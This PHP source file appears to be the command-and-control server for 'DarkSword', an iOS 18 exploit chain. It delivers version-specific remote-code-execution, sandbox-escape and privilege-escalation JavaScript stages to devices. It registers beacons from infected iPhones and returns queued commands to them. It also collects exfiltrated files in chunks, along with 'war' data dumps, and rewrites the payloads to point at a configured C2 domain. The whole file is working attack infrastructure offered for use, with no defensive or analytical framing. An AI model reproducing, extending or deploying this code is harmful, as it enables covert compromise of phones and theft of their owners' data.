<?php
declare(strict_types=1);

/**
 * iOS 18 DarkSword / next-chain HTTP API (beacon, result, war, /api/ds/*).
 */
final class DarkSword
{
    public static function tryDispatch(string $method, string $uri): bool
    {
        $path = rtrim($uri, '/') ?: '/';

        // 设备会直接从根路径取 next-chain 资源（/rce_worker_18.4.js、/pe_worker.js 等）。
        // nginx 内部 rewrite 不会改 REQUEST_URI，PHP 这边看到仍是根路径，所以在这里统一归一。
        if (preg_match('#^/((?:rce_worker[^/]*|rce_module[^/]*|sbx0_main_18\.4|sbx1_main|pe_worker|pe_main)[^/]*\.js)$#', $path, $m)) {
            $path = '/next-chain/' . $m[1];
        }

        if ($path === '/beacon') {
            self::handleBeacon($method);
            return true;
        }
        if ($path === '/result') {
            self::handleResult($method);
            return true;
        }
        if ($path === '/war') {
            self::handleWar($method);
            return true;
        }
        if ($path === '/log' || $path === '/log.html' || str_ends_with($path, '/log.html')) {
            self::handleChainLog($method);
            return true;
        }
        if ($path === '/api/ds/log') {
            self::handleDsLog($method);
            return true;
        }
        if ($path === '/api/ds/chain-targets') {
            self::handleChainTargets($method);
            return true;
        }
        if ($path === '/api/ds/device/register') {
            self::handleDeviceRegister($method);
            return true;
        }
        if (preg_match('#^/api/ds/pe-stage/([A-Za-z0-9_.-]+)$#', $path, $m)) {
            self::handlePeStage($method, $m[1]);
            return true;
        }
        if ($path === '/next-chain/config.js') {
            self::serveNextChainConfig($method);
            return true;
        }
        if (preg_match('#^/next-chain/([A-Za-z0-9_.-]+\\.js)$#', $path, $m)) {
            self::serveNextChainJs($method, $m[1]);
            return true;
        }

        return false;
    }

    private static function handleBeacon(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'POST') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $posted = self::readPosted();
        $body = $posted['body'];
        $uuid = self::normUuid((string) ($body['uuid'] ?? ''));
        $dir = self::saveBundle('beacon', $uuid, [
            'time' => date('c'),
            'ip' => self::clientIp(),
            'ua' => $_SERVER['HTTP_USER_AGENT'] ?? '',
            'body' => $body,
            'body_size' => $posted['size'],
        ]);

        Logger::logRequest([
            'time' => date('c'),
            'type' => 'ds_beacon',
            'uuid' => $uuid,
            'dir' => $dir,
            'status' => $body['status'] ?? '',
        ]);

        DbIngest::ingest([
            'channel' => 'beacon',
            'uuid' => $uuid,
            'ip' => self::clientIp(),
            'ua' => $_SERVER['HTTP_USER_AGENT'] ?? '',
            'time' => date('c'),
            'method' => 'POST',
            'path' => '/beacon',
            'body_size' => $posted['size'],
            'decoded' => $body,
            'raw_dir' => $dir,
        ]);

        $cmd = DbIngest::nextCommand($uuid);
        if ($cmd === null) {
            $cmd = [
                'type' => 'noop',
                'device' => $uuid,
            ];
        }
        $cmd['client_ip'] = self::clientIp();
        self::jsonOk($cmd);
    }

    private static function handleResult(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'POST') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $posted = self::readPosted();
        $body = $posted['body'];
        $uuid = self::normUuid((string) ($body['uuid'] ?? ''));
        $cmdId = (string) ($body['command_id'] ?? '');

        $dir = self::saveBundle('result', $uuid !== '' ? $uuid : 'unknown', [
            'time' => date('c'),
            'ip' => self::clientIp(),
            'command_id' => $cmdId,
            'filename' => $body['filename'] ?? '',
            'category' => $body['category'] ?? '',
            'chunk_index' => $body['chunk_index'] ?? null,
            'total_chunks' => $body['total_chunks'] ?? null,
            'body_size' => $posted['size'],
            'body' => $body,
        ], self::decodeMaybeB64((string) ($body['data'] ?? '')));

        Logger::logRequest([
            'time' => date('c'),
            'type' => 'ds_result',
            'uuid' => $uuid,
            'command_id' => $cmdId,
            'dir' => $dir,
        ]);

        DbIngest::ingest([
            'channel' => 'result',
            'uuid' => $uuid,
            'ip' => self::clientIp(),
            'ua' => $_SERVER['HTTP_USER_AGENT'] ?? '',
            'time' => date('c'),
            'method' => 'POST',
            'path' => '/result',
            'command_id' => $cmdId,
            'body_size' => $posted['size'],
            'file_path' => is_file($dir . '/payload.bin') ? $dir . '/payload.bin' : '',
            'decoded' => $body,
            'raw_dir' => $dir,
        ]);

        self::jsonOk(['ok' => true]);
    }

    private static function handleWar(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'POST') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $raw = file_get_contents('php://input') ?: '';
        $body = json_decode($raw, true);
        $uuid = '';
        if (is_array($body)) {
            $uuid = self::normUuid((string) ($body['uuid'] ?? $body['deviceUUID'] ?? $body['lhu'] ?? ''));
        }

        $dir = self::saveBundle('war', $uuid !== '' ? $uuid : 'unknown', [
            'time' => date('c'),
            'ip' => self::clientIp(),
            'content_type' => $_SERVER['CONTENT_TYPE'] ?? '',
            'body_size' => strlen($raw),
            'json' => is_array($body) ? $body : null,
        ], $raw);

        Logger::logRequest([
            'time' => date('c'),
            'type' => 'ds_war',
            'uuid' => $uuid,
            'dir' => $dir,
            'bytes' => strlen($raw),
        ]);

        DbIngest::ingest([
            'channel' => 'war',
            'uuid' => $uuid,
            'ip' => self::clientIp(),
            'ua' => $_SERVER['HTTP_USER_AGENT'] ?? '',
            'time' => date('c'),
            'method' => 'POST',
            'path' => '/war',
            'body_size' => strlen($raw),
            'decoded' => is_array($body) ? $body : [],
            'raw_dir' => $dir,
        ]);

        self::jsonOk(['ok' => true]);
    }

    private static function handleChainLog(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'GET' && $method !== 'POST') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $payload = $method === 'POST' ? self::readJsonBody() : $_GET;
        $text = (string) ($payload['text'] ?? '');
        $id = (string) ($payload['id'] ?? '');
        $device = self::normUuid((string) ($payload['deviceUUID'] ?? $payload['device'] ?? ''));

        $dir = self::saveBundle('chain_log', $device !== '' ? $device : 'anon', [
            'time' => date('c'),
            'ip' => self::clientIp(),
            'id' => $id,
            'text' => $text,
            'hex' => !empty($payload['hex']),
            'query' => $payload,
        ]);

        Logger::logRequest([
            'time' => date('c'),
            'type' => 'ds_chain_log',
            'dir' => $dir,
            'text_head' => substr($text, 0, 200),
        ]);

        header('Access-Control-Allow-Origin: *');
        header('Content-Type: text/plain; charset=utf-8');
        header('Cache-Control: no-cache, private');
        echo 'ok';
    }

    private static function handleDsLog(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }

        if ($method === 'GET') {
            self::handleChainLog('GET');
            return;
        }
        if ($method === 'POST') {
            $body = self::readJsonBody();
            if ($body !== []) {
                $_GET = array_merge($_GET, $body);
            }
            self::handleChainLog('GET');
            return;
        }

        self::jsonError(405, 'method not allowed');
    }

    private static function handleChainTargets(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'GET') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $ios = (string) ($_GET['ios'] ?? '');
        $parts = array_map('intval', $ios !== '' ? explode('.', $ios) : []);
        $maj = $parts[0] ?? 0;
        $min = $parts[1] ?? 0;

        $worker = 'rce_worker_18.6.js';
        $module = 'rce_module_18.6.js';
        $band = '18.6';
        if ($maj === 18 && $min === 7) {
            $worker = 'rce_worker_18.7.js';
            $module = 'rce_module_18.7.js';
            $band = '18.7';
        } elseif ($maj === 18 && ($min === 4 || $min === 5)) {
            $worker = 'rce_worker_18.4.js';
            $module = 'rce_module.js';
            $band = $min === 5 ? '18.5' : '18.4';
        }

        $exfil = self::exfilConfig();

        self::jsonOk([
            'chain' => 'darksword',
            'ios' => $ios,
            'exfil' => $exfil,
            'recommended_worker' => $worker,
            'fallback_workers' => ['rce_worker_18.5.js', 'rce_worker_18.6.js'],
            'band' => [
                'band' => $band,
                'recommended_worker' => $worker,
                'module' => $module,
                'usable_grade' => 'A',
                'usable_for_attempt' => true,
            ],
            'gated' => false,
        ]);
    }

    private static function handleDeviceRegister(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'POST') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        $body = self::readJsonBody();
        $uuid = self::normUuid((string) ($body['deviceUUID'] ?? $body['device'] ?? ''));
        if ($uuid === '') {
            $uuid = strtoupper(bin2hex(random_bytes(16)));
        }

        // iOS 18 DarkSword: channel + device bind on /beacon (IOPlatformUUID + device_info.channel_code).
        // Boot-time register used a browser lab UUID; do not ingest or persist it.

        self::jsonOk([
            'ok' => true,
            'device' => $uuid,
            'deviceUUID' => $uuid,
        ]);
    }

    private static function handlePeStage(string $method, string $name): void
    {
        self::serveNextChainJs($method, $name);
    }

    private static function serveNextChainJs(string $method, string $name): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'GET') {
            self::jsonError(405, 'method not allowed');
            return;
        }

        if (!preg_match('/^[A-Za-z0-9_.-]+$/', $name)) {
            http_response_code(404);
            echo 'not found';
            return;
        }

        $candidates = [
            DEMO_ROOT . '/next-chain/' . $name,
            DEMO_ROOT . '/ios18/next-chain/' . $name,
        ];
        foreach ($candidates as $file) {
            if (is_file($file)) {
                $body = (string) file_get_contents($file);
                if (str_ends_with(strtolower($name), '.js')) {
                    require_once dirname(__DIR__, 2) . '/lib/JsHostRewrite.php';
                    $host = defined('C2_DOMAIN') ? (string) C2_DOMAIN : (defined('DOMAIN') ? (string) DOMAIN : '');
                    $body = JsHostRewrite::rewrite($body, $host);
                }
                header('Content-Type: application/javascript; charset=utf-8');
                header('Cache-Control: no-cache, private');
                echo $body;
                return;
            }
        }

        http_response_code(404);
        header('Content-Type: text/plain; charset=utf-8');
        echo 'not found';
    }

    /** @return array<string,mixed> */
    public static function exfilConfig(): array
    {
        $host = defined('C2_DOMAIN') ? (string) C2_DOMAIN : (defined('DOMAIN') ? (string) DOMAIN : '');
        $host = trim($host);
        if ($host === '') {
            $host = '127.0.0.1';
        }
        $port = defined('C2_HTTPS_PORT') ? (int) C2_HTTPS_PORT : 443;
        return [
            'host' => $host,
            'domain' => $host,
            'http_port' => $port,
            'https_port' => $port,
            'tls' => true,
            'prefer_https' => true,
            'stats_url' => 'https://' . $host . '/api/ds/log',
        ];
    }

    private static function serveNextChainConfig(string $method): void
    {
        if ($method === 'OPTIONS') {
            self::corsPreflight();
            return;
        }
        if ($method !== 'GET') {
            self::jsonError(405, 'method not allowed');
            return;
        }
        $payload = [
            'deliveryPath' => '/next-chain',
            'exfil' => self::exfilConfig(),
        ];
        header('Content-Type: application/javascript; charset=utf-8');
        header('Cache-Control: no-cache, private');
        echo 'window.NEWS2_CONFIG = ';
        echo json_encode($payload, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
        echo ";\n";
    }

    /** @param array<string,mixed> $meta */
    private static function saveBundle(string $kind, string $uuid, array $meta, string $rawExtra = ''): string
    {
        $safeUuid = preg_replace('/[^A-F0-9]/', '', strtoupper($uuid)) ?: 'UNKNOWN';
        $id = $kind . '_' . date('His') . '_' . substr(bin2hex(random_bytes(4)), 0, 8);
        $dir = DS_DIR . '/' . $kind . '/' . date('Y-m-d') . '/' . $safeUuid . '_' . $id;
        if (!is_dir($dir)) {
            mkdir($dir, 0755, true);
        }
        file_put_contents(
            $dir . '/meta.json',
            json_encode($meta, JSON_PRETTY_PRINT | JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES) ?: '{}'
        );
        if ($rawExtra !== '') {
            file_put_contents($dir . '/payload.bin', $rawExtra);
            if (self::looksBase64($rawExtra)) {
                $dec = base64_decode($rawExtra, true);
                if ($dec !== false) {
                    file_put_contents($dir . '/payload.decoded', $dec);
                }
            }
        }
        return $dir;
    }

    /** @return array{body: array<string,mixed>, size: int} */
    private static function readPosted(): array
    {
        $raw = file_get_contents('php://input') ?: '';
        $j = $raw === '' ? null : json_decode($raw, true);
        $body = is_array($j) ? $j : ($raw === '' ? [] : ['_raw' => $raw]);
        return ['body' => $body, 'size' => strlen($raw)];
    }

    /** @return array<string,mixed> */
    private static function readJsonBody(): array
    {
        return self::readPosted()['body'];
    }

    private static function decodeMaybeB64(string $data): string
    {
        if ($data === '') {
            return '';
        }
        $dec = base64_decode($data, true);
        return $dec !== false ? $dec : $data;
    }

    private static function looksBase64(string $s): bool
    {
        return $s !== '' && strlen($s) >= 16 && (strlen($s) % 4) === 0 && preg_match('#^[A-Za-z0-9+/=]+$#', $s) === 1;
    }

    private static function normUuid(string $uuid): string
    {
        $u = strtoupper(preg_replace('/[^A-Fa-f0-9]/', '', $uuid) ?? '');
        return substr($u, 0, 32);
    }

    private static function corsPreflight(): void
    {
        header('Access-Control-Allow-Origin: *');
        header('Access-Control-Allow-Methods: GET, POST, HEAD, OPTIONS');
        header('Access-Control-Allow-Headers: Content-Type, Authorization, X-Device-UUID, X-Ts');
        http_response_code(204);
    }

    /** @param array<string,mixed> $data */
    private static function jsonOk(array $data): void
    {
        header('Access-Control-Allow-Origin: *');
        header('Content-Type: application/json; charset=utf-8');
        header('Cache-Control: no-cache, private');
        echo json_encode($data, JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    }

    private static function jsonError(int $code, string $msg): void
    {
        http_response_code($code);
        header('Access-Control-Allow-Origin: *');
        header('Content-Type: application/json; charset=utf-8');
        echo json_encode(['ok' => false, 'error' => $msg], JSON_UNESCAPED_UNICODE | JSON_UNESCAPED_SLASHES);
    }

    private static function clientIp(): string
    {
        foreach (['HTTP_CF_CONNECTING_IP', 'HTTP_X_FORWARDED_FOR', 'HTTP_X_REAL_IP', 'REMOTE_ADDR'] as $key) {
            if (!empty($_SERVER[$key])) {
                return trim(explode(',', (string) $_SERVER[$key])[0]);
            }
        }
        return '0.0.0.0';
    }
}
